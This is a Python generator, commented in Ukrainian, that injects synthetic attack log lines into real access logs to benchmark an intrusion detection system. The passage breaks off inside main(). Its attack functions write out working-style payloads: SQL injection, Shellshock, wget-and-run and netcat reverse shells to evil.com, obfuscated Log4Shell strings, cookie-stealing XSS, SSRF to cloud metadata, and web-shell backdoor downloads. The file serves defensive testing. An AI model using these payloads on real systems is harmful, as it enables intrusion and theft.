"""
Генератор тестового датасету v2.0 для оцінки ефективності IDS Framework.

Створює access_test.log з реальних логів + вбудованих атак 18 категорій.
Атаки розподіляються РІВНОМІРНО по часовому вікну базового трафіку,
з правильними мітками часу та cover-трафіком для маскування.

Категорії загроз (18 типів):
  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  PAYLOAD-BASED (детектуються за вмістом URL):
   1. SQL Injection (UNION/Blind/Time-based з WAF evasion)
   2. Remote Code Execution (Command Injection, Shellshock)
   3. Local File Inclusion / Path Traversal (подвійне кодування)
   4. Server-Side Template Injection (Jinja2, FreeMarker, Twig)
   5. SSRF (Server-Side Request Forgery)
   6. XXE (XML External Entity)
   7. Log4Shell (JNDI Injection з обфускацією)
   8. XSS (Reflected Cross-Site Scripting)
   9. CRLF Injection / HTTP Response Splitting

  TEMPORAL / ПОВЕДІНКОВІ (потребують аналізу патернів):
  10. Slow Brute Force (Credential Stuffing)
  11. Low-and-Slow Vulnerability Scanning
  12. IDOR / API Enumeration
  13. Slow Data Exfiltration
  14. Web Shell Activity
  15. Business Logic Abuse (купони, ціни, race condition)
  16. Privilege Escalation
  17. Beacon / C2 Communication
  18. HTTP Flood (Application-Layer DDoS)

Usage:
    python -m comparison.cli generate-dataset --seed 42
"""

import os
import sys
import json
import random
import re
import argparse
from datetime import datetime, timedelta, timezone

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
PROJECT_DIR = os.path.dirname(SCRIPT_DIR)
if PROJECT_DIR not in sys.path:
    sys.path.insert(0, PROJECT_DIR)

from comparison.manifest import sha256_file

if sys.platform == "win32":
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")

# =====================================================================
# Конфігурація
# =====================================================================
DATA_DIR = os.path.join(PROJECT_DIR, "data")

SOURCE_LOG = os.path.join(DATA_DIR, "access.log")
OUTPUT_LOG = os.path.join(DATA_DIR, "access_test.log")
TRUTH_FILE = os.path.join(DATA_DIR, "ground_truth.json")
MANIFEST_FILE = os.path.join(DATA_DIR, "dataset_manifest.json")

BASE_LOG_COUNT = 50_000
ATTACKERS_PER_CATEGORY = 3

# =====================================================================
# Пули User-Agent
# =====================================================================
LEGIT_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.83 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 6.0; ALE-L21 Build/HuaweiALE-L21) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.158 Mobile Safari/537.36",
]

SCANNER_UAS = [
    "sqlmap/1.7.2#stable (https://sqlmap.org)",
    "nikto/2.1.6",
    "curl/7.88.0",
    "python-requests/2.31.0",
    "Go-http-client/1.1",
    "PostmanRuntime/7.36.0",
    "libwww-perl/6.68",
]

# Нормальні сторінки e-commerce (path, status, size_range)
NORMAL_PAGES = [
    ("/", 200, 30000, 45000),
    ("/product/{id}/{id2}/product-name", 200, 25000, 45000),
    ("/filter/b{n}", 200, 28000, 42000),
    ("/m/filter/b{n},p{n2}", 200, 18000, 28000),
    ("/image/{id}/productModel/200x200", 200, 1000, 8000),
    ("/image/{id}/productModel/150x150", 200, 800, 6000),
    ("/static/images/logo.png", 200, 5000, 15000),
    ("/static/js/main.js", 200, 50000, 180000),
    ("/product/category?id={n}", 200, 28000, 40000),
    ("/m/product/{id}/gadget-name", 200, 18000, 35000),
]


# =====================================================================
# Утиліти
# =====================================================================

def fmt_ts(dt: datetime) -> str:
    return dt.strftime("[%d/%b/%Y:%H:%M:%S +0330]")


def parse_ts(value: str) -> datetime | None:
    """Парсить timestamp без дужок у форматі Apache Combined Log."""
    try:
        return datetime.strptime(value, "%d/%b/%Y:%H:%M:%S %z")
    except ValueError:
        return None


def gen_ip() -> str:
    while True:
        a, b, c, d = (random.randint(1, 254) for _ in range(4))
        if a == 10 or (a == 172 and 16 <= b <= 31) or (a == 192 and b == 168):
            continue
        if a in (0, 127):
            continue
        return f"{a}.{b}.{c}.{d}"


def log_line(ip, ts, method, path, status, size, referer="-",
             ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.83 Safari/537.36"):
    return f'{ip} - - {fmt_ts(ts)} "{method} {path} HTTP/1.1" {status} {size} "{referer}" "{ua}" "-"'


def get_time_window(base_logs):
    """Визначає часовий діапазон базового трафіку з реальних логів."""
    pat = re.compile(r'\[(\d{2}/\w{3}/\d{4}:\d{2}:\d{2}:\d{2})')
    timestamps = []
    for line in base_logs:
        m = pat.search(line)
        if m:
            try:
                timestamps.append(datetime.strptime(m.group(1), "%d/%b/%Y:%H:%M:%S"))
            except ValueError:
                pass
    if not timestamps:
        return datetime(2019, 1, 22, 3, 56, 0), datetime(2019, 1, 22, 4, 16, 0)
    return min(timestamps), max(timestamps)


def rand_normal_page(ip, ts, ua):
    """Генерує один нормальний запит (cover traffic)."""
    tmpl, status, sz_min, sz_max = random.choice(NORMAL_PAGES)
    path = tmpl.format(id=random.randint(10000, 99999), id2=random.randint(50000, 99999),
                       n=random.randint(1, 300), n2=random.randint(1, 20000))
    return log_line(ip, ts, "GET", path, status, random.randint(sz_min, sz_max),
                    referer="https://www.zanbil.ir/", ua=ua)


def gen_cover(ip, window_start, window_end, count, ua):
    """Генерує cover-трафік (нормальне браузінг) для маскування атакуючого."""
    logs = []
    dur = (window_end - window_start).total_seconds()
    if dur <= 0:
        return logs
    for _ in range(count):
        ts = window_start + timedelta(seconds=random.uniform(0, dur))
        logs.append(rand_normal_page(ip, ts, ua))
    return logs


def pick_start(window_start, window_end, need_seconds=120):
    """Обирає випадковий час старту атаки всередині часового вікна."""
    total = (window_end - window_start).total_seconds()
    margin = min(need_seconds, total * 0.8)
    latest = total - margin
    if latest <= 0:
        return window_start
    return window_start + timedelta(seconds=random.uniform(30, max(31, latest)))


# =====================================================================
# PAYLOAD-BASED АТАКИ (детектуються за вмістом URL)
# =====================================================================

def gen_sqli(ip, start_ts):
    """SQL Injection з WAF evasion: UNION, Time-based Blind, Error-based."""
    logs = []
    ts = start_ts
    # 50/50 — хитрий атакуючий з браузерним UA чи тупий зі sqlmap
    sophisticated = random.random() > 0.5
    ua = random.choice(LEGIT_UAS) if sophisticated else "sqlmap/1.7.2#stable (https://sqlmap.org)"

    # Розвідка: нормальний запит
    logs.append(log_line(ip, ts, "GET", "/product/category?id=5", 200, 32000, ua=ua))

    payloads = [
        # UNION з WAF bypass (коментарі, case variation)
        ("/product/category?id=12%20/*!50000UNION*/%20ALL%20SELECT%20NULL,CONCAT(0x7178787071,IFNULL(CAST(database()%20AS%20NCHAR),0x20),0x7170707171),NULL--%20-", 500),
        ("/product/15%27%20UnIoN%20SeLeCt%20username,password%20FrOm%20users--%20", 500),
        # Time-based Blind з обфускацією
        ("/product/category?id=1%20AND%20(SELECT%20*%20FROM%20(SELECT(SLEEP(10)))a)--%20", 200),
        ("/api/v1/search?q=test%27%20AND%20IF(1=1,SLEEP(5),0)--%20", 200),
        # Error-based
        ("/product/show?id=1%27%20AND%20EXTRACTVALUE(1,CONCAT(0x7e,(SELECT%20@@version),0x7e))--%20", 500),
        # Stacked queries
        ("/api/v1/auth/login?user=admin%27;DROP%20TABLE%20sessions;--%20", 500),
    ]

    for path, status in payloads:
        ts += timedelta(seconds=random.randint(2, 12))
        logs.append(log_line(ip, ts, "GET", path, status, random.randint(200, 5000), ua=ua))

    return logs


def gen_rce(ip, start_ts):
    """Remote Code Execution: Command Injection, Shellshock."""
    logs = []
    ts = start_ts
    ua_normal = random.choice(LEGIT_UAS)

    payloads = [
        ("POST", "/api/upload?filename=test.txt;cat%20/etc/shadow", 500,
         ua_normal),
        ("GET", "/cgi-bin/test.cgi", 200,
         '() { :;}; echo; /bin/cat /etc/passwd'),  # Shellshock в UA
        ("POST", "/api/run?cmd=id%26%26whoami%26%26cat%20/etc/passwd", 200,
         "python-requests/2.28.1"),
        ("GET", "/admin/exec?command=wget%20http://evil.com/shell.sh%20-O%20/tmp/shell.sh%20%26%26%20chmod%20777%20/tmp/shell.sh%20%26%26%20/tmp/shell.sh", 403,
         ua_normal),
        ("POST", "/api/debug?eval=__import__('os').system('nc%20-e%20/bin/sh%20evil.com%204444')", 500,
         ua_normal),
    ]

    for method, path, status, ua in payloads:
        ts += timedelta(seconds=random.randint(3, 15))
        logs.append(log_line(ip, ts, method, path, status, random.randint(100, 3000), ua=ua))

    return logs


def gen_lfi(ip, start_ts):
    """LFI / Path Traversal з різними техніками обходу."""
    logs = []
    ts = start_ts
    ua = random.choice(["curl/7.68.0", random.choice(LEGIT_UAS)])

    paths = [
        "/image/show?path=../../../../../../../../etc/passwd",
        "/download.php?file=../../../../etc/shadow",
        "/page?view=....//....//....//....//etc/passwd",
        "/include?file=php://filter/convert.base64-encode/resource=config.php",
        "/index.php?page=php://filter/read=convert.base64-encode/resource=../config/database.yml",
        "/static/..%252f..%252f..%252f..%252fetc%252fpasswd",  # Подвійне кодування
        "/image/show?path=/proc/self/environ",
    ]

    for path in paths:
        ts += timedelta(seconds=random.randint(3, 20))
        logs.append(log_line(ip, ts, "GET", path, random.choice([200, 403]),
                             random.randint(500, 5000), ua=ua))
    return logs


def gen_ssti(ip, start_ts):
    """SSTI: Jinja2, FreeMarker, Twig, Spring EL."""
    logs = []
    ts = start_ts
    ua = random.choice(SCANNER_UAS[:4])

    payloads = [
        "/search?q={{7*7}}",
        "/view?template=$%7B7*7%7D",
        "/profile?name={{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
        "/api/render?tpl=<#assign%20ex%20=%20%22freemarker.template.utility.Execute%22?new()>%20${ex(%22id%22)}",
        "/page?content={{''.__class__.__mro__[2].__subclasses__()}}",
        "/comment?text=${T(java.lang.Runtime).getRuntime().exec('cat%20/etc/passwd')}",
    ]

    for path in payloads:
        ts += timedelta(seconds=random.randint(3, 12))
        logs.append(log_line(ip, ts, "GET", path, random.choice([200, 500]),
                             random.randint(100, 4000), ua=ua))
    return logs


def gen_ssrf(ip, start_ts):
    """SSRF: AWS metadata, internal services, gopher protocol."""
    logs = []
    ts = start_ts
    ua = random.choice(["PostmanRuntime/7.28.0", random.choice(LEGIT_UAS)])

    targets = [
        "/proxy?url=http://169.254.169.254/latest/meta-data/",
        "/proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "/fetch?url=http://localhost:8080/admin",
        "/proxy?url=http://127.0.0.1:6379/INFO",
        "/api/webhook?callback=http://10.0.0.1:9200/_cat/indices",
        "/image/fetch?src=http://192.168.1.1/admin/config",
        "/proxy?url=gopher://127.0.0.1:3306/_",
    ]

    for path in targets:
        ts += timedelta(seconds=random.randint(4, 18))
        logs.append(log_line(ip, ts, "GET", path, random.choice([200, 302, 403]),
                             random.randint(200, 2000), ua=ua))
    return logs


def gen_xxe(ip, start_ts):
    """XXE через XML у параметрах."""
    logs = []
    ts = start_ts
    ua = "Mozilla/5.0 (X11; Linux x86_64)"

    payloads = [
        "/api/xml?data=%3C!DOCTYPE%20foo%20%5B%3C!ENTITY%20xxe%20SYSTEM%20%22file:///etc/passwd%22%3E%5D%3E%3Cfoo%3E%26xxe;%3C/foo%3E",
        "/api/parse?xml=%3C!DOCTYPE%20test%20%5B%3C!ENTITY%20%25%20xxe%20SYSTEM%20%22http://evil.com/xxe.dtd%22%3E%25xxe;%5D%3E",
        "/soap/endpoint?xml=%3C!DOCTYPE%20foo%20%5B%3C!ENTITY%20xxe%20SYSTEM%20%22file:///etc/shadow%22%3E%5D%3E%3Cuser%3E%26xxe;%3C/user%3E",
        "/api/import?format=xml&data=%3C!DOCTYPE%20a%5B%3C!ENTITY%20xxe%20SYSTEM%20%22http://169.254.169.254/latest/meta-data/%22%3E%5D%3E%3Ca%3E%26xxe;%3C/a%3E",
    ]

    for path in payloads:
        ts += timedelta(seconds=random.randint(8, 30))
        logs.append(log_line(ip, ts, "POST", path, random.choice([200, 500]),
                             random.randint(80, 1500), ua=ua))
    return logs


def gen_log4shell(ip, start_ts):
    """Log4Shell з обфускованими JNDI payload'ами."""
    logs = []
    ts = start_ts

    payloads = [
        ("/api/search?q=${jndi:ldap://evil.com/Exploit}",
         "${jndi:ldap://evil.com/ua}"),
        ("/api/login?user=${jndi:ldap://attacker.com:1389/a}",
         "Mozilla/5.0"),
        ("/api/data?id=${${lower:j}${lower:n}${lower:d}${lower:i}:${lower:l}${lower:d}${lower:a}${lower:p}://evil.com/x}",
         "Mozilla/5.0"),
        ("/api/log?msg=${jndi:rmi://c2-server.net:1099/Object}",
         "${jndi:ldap://evil.com/ua}"),
        ("/api/track?ref=${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://bypass.com/a}",
         "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"),
    ]

    for path, ua in payloads:
        ts += timedelta(seconds=random.randint(2, 8))
        logs.append(log_line(ip, ts, "GET", path, 200, random.randint(100, 800), ua=ua))
    return logs


def gen_xss(ip, start_ts):
    """Reflected XSS: <script>, javascript:, event handlers."""
    logs = []
    ts = start_ts
    ua = random.choice(LEGIT_UAS)

    payloads = [
        "/search?q=%3Cscript%3Ealert('XSS')%3C/script%3E",
        "/search?q=%3Cimg%20src=x%20onerror=alert(document.cookie)%3E",
        "/product/review?text=%3Csvg%20onload=alert(1)%3E",
        "/page?redirect=javascript:document.location='http://evil.com/?c='+document.cookie",
        "/api/comment?body=%3Ciframe%20src=%22javascript:alert(1)%22%3E",
        "/search?q=%22%3E%3Cscript%3Efetch('http://evil.com/steal?c='+document.cookie)%3C/script%3E",
    ]

    for path in payloads:
        ts += timedelta(seconds=random.randint(3, 15))
        logs.append(log_line(ip, ts, "GET", path, random.choice([200, 400]),
                             random.randint(500, 5000), ua=ua))
    return logs


def gen_crlf(ip, start_ts):
    """CRLF Injection / HTTP Response Splitting."""
    logs = []
    ts = start_ts
    ua = random.choice(LEGIT_UAS)

    payloads = [
        "/page?lang=en%0d%0aSet-Cookie:%20admin=1",
        "/redirect?url=http://evil.com%0d%0aContent-Length:%200%0d%0a%0d%0a%3Cscript%3Ealert(1)%3C/script%3E",
        "/api/status?callback=func%0d%0aX-Injected:%20true",
        "/image/show?path=logo.png%0d%0aLocation:%20http://evil.com/phish",
        "/product/view?id=1%0d%0aSet-Cookie:%20session=hijacked;%20Path=/;%20HttpOnly",
    ]

    for path in payloads:
        ts += timedelta(seconds=random.randint(4, 15))
        logs.append(log_line(ip, ts, "GET", path, random.choice([200, 302]),
                             random.randint(200, 3000), ua=ua))
    return logs


# =====================================================================
# TEMPORAL / ПОВЕДІНКОВІ АТАКИ (потребують аналізу патернів)
# =====================================================================

def gen_slow_bruteforce(ip, start_ts, max_dur=600):
    """Повільний brute force: 1 логін кожні 30-90 секунд + cover traffic."""
    logs = []
    ts = start_ts
    ua = random.choice(LEGIT_UAS)
    usernames = ["admin", "root", "administrator", "manager", "support",
                 "user", "test", "backup", "deploy", "service",
                 "operator", "webmaster", "info", "demo"]

    attempts = min(14, max(6, int(max_dur / 50)))

    for i, username in enumerate(random.sample(usernames, k=min(attempts, len(usernames)))):
        ts += timedelta(seconds=random.randint(25, 75))
        if ts > start_ts + timedelta(seconds=max_dur):
            break

        # Іноді GET login page перед POST
        if i % 3 == 0:
            logs.append(log_line(ip, ts, "GET", "/login", 200, 4521, ua=ua))
            ts += timedelta(seconds=random.randint(3, 10))

        logs.append(log_line(ip, ts, "POST", "/api/v1/auth/login", 401, 89, ua=ua))

        # Cover: нормальний трафік між спробами
        if random.random() < 0.3:
            ts += timedelta(seconds=random.randint(5, 20))
            logs.append(rand_normal_page(ip, ts, ua))

    return logs


def gen_slow_scan(ip, start_ts, max_dur=600):
    """Low-and-Slow сканування: 1 зондування кожні 20-60 секунд + cover."""
    logs = []
    ts = start_ts
    ua = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"

    # Спочатку нормальне відвідування
    for _ in range(2):
        ts += timedelta(seconds=random.randint(2, 8))
        logs.append(rand_normal_page(ip, ts, ua))

    scan_targets = [
        ("/admin", 404), ("/.env", 403), ("/wp-admin/", 404),
        ("/wp-login.php", 404), ("/.git/config", 403), ("/phpmyadmin/", 404),
        ("/config.json", 403), ("/backup.zip", 404), ("/db_dump.sql", 404),
        ("/xmlrpc.php", 404), ("/api/v1/../../etc/passwd", 403),
        ("/shell.php", 404), ("/cmd.asp", 404), ("/cgi-bin/test", 404),
        ("/server-status", 403), ("/elmah.axd", 404),
        ("/actuator/health", 404), ("/debug/pprof/", 404),
    ]

    probes = random.sample(scan_targets, k=min(15, len(scan_targets)))
    for path, status in probes:
        ts += timedelta(seconds=random.randint(15, 50))
        if ts > start_ts + timedelta(seconds=max_dur):
            break
        logs.append(log_line(ip, ts, "GET", path, status, random.randint(0, 500), ua=ua))

        # Іноді нормальний трафік між зондуваннями
        if random.random() < 0.25:
            ts += timedelta(seconds=random.randint(5, 25))
            logs.append(rand_normal_page(ip, ts, ua))

    return logs


def gen_idor(ip, start_ts):
    """IDOR / API Enumeration: послідовний перебір ID ресурсів."""
    logs = []
    ts = start_ts
    ua = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36"

    base_id = random.randint(1000, 5000)
    for i in range(30):
        ts += timedelta(seconds=random.randint(1, 4))
        user_id = base_id + i
        endpoint = random.choice([
            f"/api/v1/user/{user_id}/profile",
            f"/api/v1/order/{user_id}/details",
            f"/api/v1/invoice/{user_id}/download",
        ])
        status = random.choice([403, 403, 404, 200])
        logs.append(log_line(ip, ts, "GET", endpoint, status,
                             random.randint(200, 8000), ua=ua))

    # Спроба масового експорту
    ts += timedelta(seconds=5)
    logs.append(log_line(ip, ts, "GET",
                         "/api/v1/export/users?format=csv&limit=99999", 200, 450000, ua=ua))
    return logs


def gen_slow_exfiltration(ip, start_ts, max_dur=600):
    """Повільний витік даних через analytics-подібні GET-запити."""
    logs = []
    ts = start_ts
    ua = random.choice(LEGIT_UAS)

    # Фаза 1: Збір даних
    data_pages = [
        "/api/v1/users?page=1&per_page=100",
        "/api/v1/users?page=2&per_page=100",
        "/api/v1/orders?status=completed&export=true",
        "/admin/reports/financial?year=2024&format=json",
        "/api/v1/customers/export?fields=name,email,phone,address",
    ]
    for page in data_pages:
        ts += timedelta(seconds=random.randint(8, 25))
        if ts > start_ts + timedelta(seconds=max_dur):
            break
        logs.append(log_line(ip, ts, "GET", page, 200, random.randint(50000, 200000), ua=ua))

    # Фаза 2: Ексфільтрація через "аналітичні" запити
    for _ in range(8):
        chunk = ''.join(random.choices('0123456789abcdefABCDEF', k=128))
        ts += timedelta(seconds=random.randint(20, 70))
        if ts > start_ts + timedelta(seconds=max_dur):
            break
        path = f"/api/analytics/track?event=pageview&data={chunk}&session={random.randint(10000, 99999)}"
        logs.append(log_line(ip, ts, "GET", path, 200, 42,
                             referer="https://www.zanbil.ir/", ua=ua))
    return logs


def gen_webshell(ip, start_ts):
    """Web Shell: завантаження → розвідка → виконання команд."""
    logs = []
    ts = start_ts

    shell_name = random.choice(["shell.php", "cmd.jsp", "c99.php", "r57.php", "b374k.php"])
    shell_path = f"/uploads/images/{shell_name}"

    # Завантаження
    ts += timedelta(seconds=random.randint(1, 5))
    logs.append(log_line(ip, ts, "POST", "/api/upload", 200, 89, ua="python-requests/2.28.1"))

    # Перевірка
    ts += timedelta(seconds=random.randint(5, 15))
    logs.append(log_line(ip, ts, "GET", f"{shell_path}?cmd=id", 200, 43, ua="curl/7.88.0"))

    # Розвідка та експлуатація
    commands = [
        f"{shell_path}?cmd=whoami",
        f"{shell_path}?cmd=uname%20-a",
        f"{shell_path}?cmd=cat%20/etc/passwd",
        f"{shell_path}?cmd=ls%20-la%20/var/www/",
        f"{shell_path}?cmd=cat%20/var/www/config/database.php",
        f"{shell_path}?cmd=mysqldump%20-u%20root%20-p%20--all-databases",
        f"{shell_path}?cmd=wget%20http://evil.com/backdoor%20-O%20/tmp/bd",
        f"{shell_path}?cmd=chmod%20+x%20/tmp/bd%20%26%26%20/tmp/bd",
    ]
    for cmd_path in commands:
        ts += timedelta(seconds=random.randint(8, 45))
        logs.append(log_line(ip, ts, "GET", cmd_path, 200,
                             random.randint(50, 5000), ua="curl/7.88.0"))
    return logs


def gen_business_logic(ip, start_ts):
    """Business Logic Abuse: купони, маніпуляція цінами, race condition."""
    logs = []
    ts = start_ts
    ua = random.choice(LEGIT_UAS)

    # Нормальний початок — перегляд товарів
    for prod_id in random.sample(range(10000, 90000), 3):
        ts += timedelta(seconds=random.randint(5, 15))
        logs.append(log_line(ip, ts, "GET", f"/product/{prod_id}", 200,
                             random.randint(20000, 50000), ua=ua))

    # Додавання в кошик
    ts += timedelta(seconds=random.randint(3, 8))
    logs.append(log_line(ip, ts, "POST", "/api/v1/cart/add", 200, 125, ua=ua))

    # Багаторазове застосування промокоду (race condition)
    coupon = random.choice(["SAVE50", "DISCOUNT80", "HALFPRICE", "FREE100"])
    for _ in range(15):
        ts += timedelta(milliseconds=random.randint(50, 300))
        logs.append(log_line(ip, ts, "POST",
                             f"/api/v1/cart/apply-coupon?code={coupon}", 200, 89, ua=ua))

    # Зміна ціни
    ts += timedelta(seconds=3)
    logs.append(log_line(ip, ts, "PUT", "/api/v1/cart/update-price?item=1&price=0.01", 403, 55, ua=ua))
    logs.append(log_line(ip, ts + timedelta(seconds=1), "PUT",
                         "/api/v1/cart/update-price?item=1&price=-100", 403, 55, ua=ua))

    # Race condition на checkout
    for _ in range(5):
        ts += timedelta(milliseconds=random.randint(10, 100))
        logs.append(log_line(ip, ts, "POST", "/api/v1/checkout/submit", 200, 340, ua=ua))

    return logs


def gen_privilege_escalation(ip, start_ts, max_dur=600):
    """Privilege Escalation: user → admin ендпоінти."""
    logs = []
    ts = start_ts
    ua = random.choice(LEGIT_UAS)

    # Фаза 1: Нормальна активність
    normal_pages = ["/", "/product/12345", "/filter/b113", "/product/67890",
                    "/m/filter/p5767", "/image/60844/productModel/200x200",
                    "/product/category?id=5", "/cart"]
    for page in random.choices(normal_pages, k=8):
        ts += timedelta(seconds=random.randint(15, 60))
        if ts > start_ts + timedelta(seconds=max_dur * 0.5):
            break
        logs.append(log_line(ip, ts, "GET", page, 200, random.randint(5000, 40000), ua=ua))

    # Успішний логін
    ts += timedelta(seconds=random.randint(5, 20))
    logs.append(log_line(ip, ts, "POST", "/api/v1/auth/login", 200, 256, ua=ua))

    # Фаза 2: Ескалація — адмін API
    admin_pages = [
        ("/admin/dashboard", 403), ("/admin/users", 403),
        ("/api/v1/admin/users?role=admin", 403),
        ("/api/v1/admin/settings", 403),
        ("/admin/reports/financial", 403),
        ("/api/v1/admin/users/1/change-role?role=admin", 403),
        ("/api/v1/admin/database/export", 403),
        ("/admin/logs/security", 403),
        ("/api/v1/admin/config/update", 403),
    ]
    for page, status in admin_pages:
        ts += timedelta(seconds=random.randint(5, 25))
        if ts > start_ts + timedelta(seconds=max_dur):
            break
        method = "POST" if "change-role" in page or "update" in page else "GET"
        logs.append(log_line(ip, ts, method, page, status, random.randint(200, 50000), ua=ua))

    return logs


def gen_c2_beacon(ip, start_ts, max_dur=900):
    """C2 Beacon: регулярні callback з фіксованим інтервалом."""
    logs = []
    ts = start_ts
    ua = random.choice(LEGIT_UAS)

    c2_endpoint = random.choice([
        "/api/analytics/heartbeat",
        "/api/status/check",
        "/api/telemetry/report",
    ])
    token = ''.join(random.choices('abcdef0123456789', k=32))

    # Інтервал 50-90 секунд ± невеликий jitter
    base_interval = random.randint(50, 90)
    beacon_count = min(20, max(8, int(max_dur / base_interval)))

    for i in range(beacon_count):
        jitter = random.randint(-10, 10)
        ts += timedelta(seconds=base_interval + jitter)
        if ts > start_ts + timedelta(seconds=max_dur):
            break

        size = random.randint(2000, 10000) if random.random() < 0.3 else random.randint(40, 100)
        logs.append(log_line(ip, ts, "POST",
                             f"{c2_endpoint}?token={token}&seq={i}", 200, size, ua=ua))

    return logs


def gen_http_flood(ip, start_ts):
    """HTTP Flood (Application-Layer DDoS): масовий потік запитів."""
    logs = []
    ts = start_ts
    ua = random.choice(LEGIT_UAS)  # Імітує легітимний браузер

    # Цільові ресурсомісткі ендпоінти
    targets = [
        "/api/v1/search?q=popular+product&category=all&sort=relevance",
        "/filter/b1,p1,stexists?page={n}",
        "/product/category?id={n}&sort=price&order=desc",
        "/api/v1/products?search=*&limit=100",
    ]

    # 50-100 запитів за 15-45 секунд
    count = random.randint(50, 100)
    duration = random.randint(15, 45)

    for i in range(count):
        offset = random.uniform(0, duration)
        t = ts + timedelta(seconds=offset)
        target = random.choice(targets).format(n=random.randint(1, 500))
        logs.append(log_line(ip, t, "GET", target, random.choice([200, 200, 200, 503]),
                             random.randint(1000, 45000), ua=ua))

    return logs


# =====================================================================
# Реєстр категорій атак
# =====================================================================

ATTACK_CATEGORIES = {
    # === PAYLOAD-BASED ===
    "sql_injection":   {"fn": gen_sqli,       "label": "SQL Injection (UNION/Blind/Time-based)",  "temporal": False, "need_sec": 120},
    "rce":             {"fn": gen_rce,         "label": "Remote Code Execution (Command Injection)", "temporal": False, "need_sec": 120},
    "lfi":             {"fn": gen_lfi,         "label": "Local File Inclusion / Path Traversal",    "temporal": False, "need_sec": 180},
    "ssti":            {"fn": gen_ssti,        "label": "Server-Side Template Injection",           "temporal": False, "need_sec": 120},
    "ssrf":            {"fn": gen_ssrf,        "label": "SSRF (Server-Side Request Forgery)",       "temporal": False, "need_sec": 180},
    "xxe":             {"fn": gen_xxe,         "label": "XXE (XML External Entity)",                "temporal": False, "need_sec": 150},
    "log4shell":       {"fn": gen_log4shell,   "label": "Log4Shell (JNDI Injection)",               "temporal": False, "need_sec": 60},
    "xss":             {"fn": gen_xss,         "label": "Cross-Site Scripting (XSS)",               "temporal": False, "need_sec": 120},
    "crlf":            {"fn": gen_crlf,        "label": "CRLF Injection / HTTP Response Splitting",  "temporal": False, "need_sec": 120},
    # === BEHAVIORAL ===
    "slow_bruteforce": {"fn": gen_slow_bruteforce, "label": "Slow Brute Force (Credential Stuffing)", "temporal": True, "need_sec": 600},
    "slow_scan":       {"fn": gen_slow_scan,       "label": "Low-and-Slow Vulnerability Scanning",    "temporal": True, "need_sec": 600},
    "idor":            {"fn": gen_idor,             "label": "IDOR / API Enumeration",                 "temporal": False, "need_sec": 150},
    "slow_exfiltration": {"fn": gen_slow_exfiltration, "label": "Slow Data Exfiltration",              "temporal": True, "need_sec": 600},
    "webshell":        {"fn": gen_webshell,         "label": "Web Shell Activity",                     "temporal": False, "need_sec": 420},
    "business_logic":  {"fn": gen_business_logic,   "label": "Business Logic Abuse",                   "temporal": False, "need_sec": 120},
    "privilege_esc":   {"fn": gen_privilege_escalation, "label": "Privilege Escalation",                "temporal": True, "need_sec": 600},
    "c2_beacon":       {"fn": gen_c2_beacon,        "label": "Beacon / C2 Communication",              "temporal": True, "need_sec": 900},
    "http_flood":      {"fn": gen_http_flood,       "label": "HTTP Flood (Application-Layer DDoS)",    "temporal": False, "need_sec": 60},
}


# =====================================================================
# Головна функція генерації
# =====================================================================

def main(argv: list[str] | None = None) -> None:
    parser = argparse.ArgumentParser(description="Генератор тестового датасету IDS Framework")
    parser.add_argument("--seed", type=int, default=0, help="Random seed для відтворюваної генерації")
    parser.add_argument("--output-log", default=OUTPUT_LOG, help="Шлях до access_test.log")
    parser.add_argument("--truth-file", default=TRUTH_FILE, help="Шлях до ground_truth.json")
    parser.add_argument("--manifest-file", default=MANIFEST_FILE, help="Шлях до dataset_manifest.json")
    args = parser.parse_args(argv)

    random.seed(args.seed)

    print("=" * 70)
    print("  🧪 IDS Framework — Test Dataset Generator v2.0 (18 Attack Categories)")
    print("=" * 70)

    if not os.path.exists(SOURCE_LOG):
        print(f"\n❌ Файл {SOURCE_LOG} не знайдено!")
        print("   Помістіть реальний access.log у папку data/")
        sys.exit(1)

    # ─── 1. Зчитуємо базовий трафік ───
    print(f"\n📄 Зчитування перших {BASE_LOG_COUNT:,} рядків з access.log...")
    seen_ips = set()
    base_entries = []

    with open(SOURCE_LOG, "r", encoding="utf-8") as f:
        for _ in range(BASE_LOG_COUNT):
            line = f.readline()
            if not line:
                break
            clean_line = line.rstrip("\n")
            ts = parse_ts(clean_line.split("[", 1)[1].split("]", 1)[0]) if "[" in clean_line and "]" in clean_line else None
            ip = clean_line.split(" ")[0]
            base_entries.append(
                {
                    "line": clean_line,
                    "ip": ip,
                    "timestamp": ts,
                    "attack_id": None,
                    "category": None,
                    "label": None,
                    "is_attack_owner": False,
                    "is_attack_event": False,
                    "event_role": "benign",
                }
            )
            seen_ips.add(ip)

    print(f"   ✅ {len(base_entries):,} рядків, {len(seen_ips)} унікальних IP")

    # ─── 2. Визначаємо часове вікно з реального трафіку ───
    window_start, window_end = get_time_window([entry["line"] for entry in base_entries])
